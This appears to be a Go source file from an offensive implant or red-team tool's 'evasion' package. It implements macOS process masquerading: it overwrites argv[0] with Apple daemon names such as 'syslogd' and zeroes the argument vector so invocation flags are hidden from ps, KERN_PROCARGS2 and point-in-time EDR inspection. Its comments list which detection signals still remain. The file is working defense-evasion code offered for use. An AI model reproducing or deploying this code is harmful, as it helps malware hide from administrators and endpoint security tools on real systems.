//go:build darwin

package evasion

import (
	"fmt"
	"os"
	"unsafe"
)

// mac-3 — process disguise on macOS, pure Go / no cgo.
//
// Unlike Linux there is no prctl(PR_SET_NAME) and no /proc/self/cmdline. What
// `ps`, `top` and Activity Monitor display is derived from the process argument
// vector reported by the kernel via sysctl KERN_PROCARGS2. Empirically (verified
// on macOS 26.x/arm64) that view reflects the process's *live* argv memory, and
// the Go runtime lays argv[0..n] out contiguously in a writable region separated
// by NULs — exactly as on Linux — so overwriting the backing bytes changes both
// the displayed command line and the short name. setprogname()/_NSGetArgv (cgo)
// are therefore NOT required for the ps-visible surface.
//
// HONEST rest-gaps (not portable-Go fixable, so not claimed):
//   - The Endpoint Security exec event (ES_EVENT_TYPE_NOTIFY_EXEC) captures argv
//     at exec, BEFORE this self-scrub runs. EDR that records exec arguments still
//     has the real flags; the scrub only defeats point-in-time inspection.
//   - The Mach-O image path (proc_pidpath / `ps -o comm` on some tools resolves
//     the executable path, not argv[0]) is untouched. A process masquerading as
//     "syslogd" whose real path is /tmp/rascal is a masquerade tell.
//   - Code-signing authority is untouched: an ad-hoc/unsigned binary carrying an
//     Apple daemon name is itself an IOC (see mac-6). Choosing the *installed*
//     binary name/path at persistence time is the durable disguise; this runtime
//     rewrite is the point-in-time complement.

// setProcessName rewrites argv[0] in place, which drives the name shown by ps /
// Activity Monitor on macOS. It is bounded to argv[0]'s original byte slot (the
// bytes up to the NUL before argv[1]); a longer name is truncated to fit rather
// than corrupt the argv[1] boundary. Realistic daemon names ("syslogd",
// "mdworker", "cfprefsd") are short, so truncation rarely bites. To also strip
// the invocation flags, pair this with ScrubArgv (Apply does so).
func setProcessName(name string) error {
	if name == "" {
		return fmt.Errorf("empty process name")
	}
	if len(os.Args) == 0 || len(os.Args[0]) == 0 {
		return fmt.Errorf("no argv[0] to rewrite")
	}
	s := os.Args[0]
	slot := unsafe.Slice(unsafe.StringData(s), len(s))
	for i := range slot {
		slot[i] = 0
	}
	copy(slot, name) // truncates to len(slot); remainder stays NUL-padded
	return nil
}

// scrubArgv overwrites the argument vector in place so a live read of the
// process args (ps, KERN_PROCARGS2, EDR point-in-time capture) no longer reveals
// the invocation flags. When procName is set, the whole contiguous argv block is
// rewritten to procName (NUL-padded) so the displayed name and the scrubbed args
// are consistent; when empty, argv[0] is preserved and only argv[1:] is zeroed.
// Identical in mechanism to the Linux path — the argv region is contiguous and
// writable on macOS too (verified).
func scrubArgv(procName string) error {
	if len(os.Args) == 0 {
		return nil
	}

	if procName == "" {
		for i := 1; i < len(os.Args); i++ {
			s := os.Args[i]
			if len(s) == 0 {
				continue
			}
			b := unsafe.Slice(unsafe.StringData(s), len(s))
			for j := range b {
				b[j] = 0
			}
		}
		return nil
	}

	first := os.Args[0]
	last := os.Args[len(os.Args)-1]
	start := unsafe.Pointer(unsafe.StringData(first))
	end := uintptr(unsafe.Pointer(unsafe.StringData(last))) + uintptr(len(last))
	span := int(end - uintptr(start))
	if span <= 0 {
		return nil
	}
	region := unsafe.Slice((*byte)(start), span)
	for i := range region {
		region[i] = 0
	}
	copy(region, procName)
	return nil
}
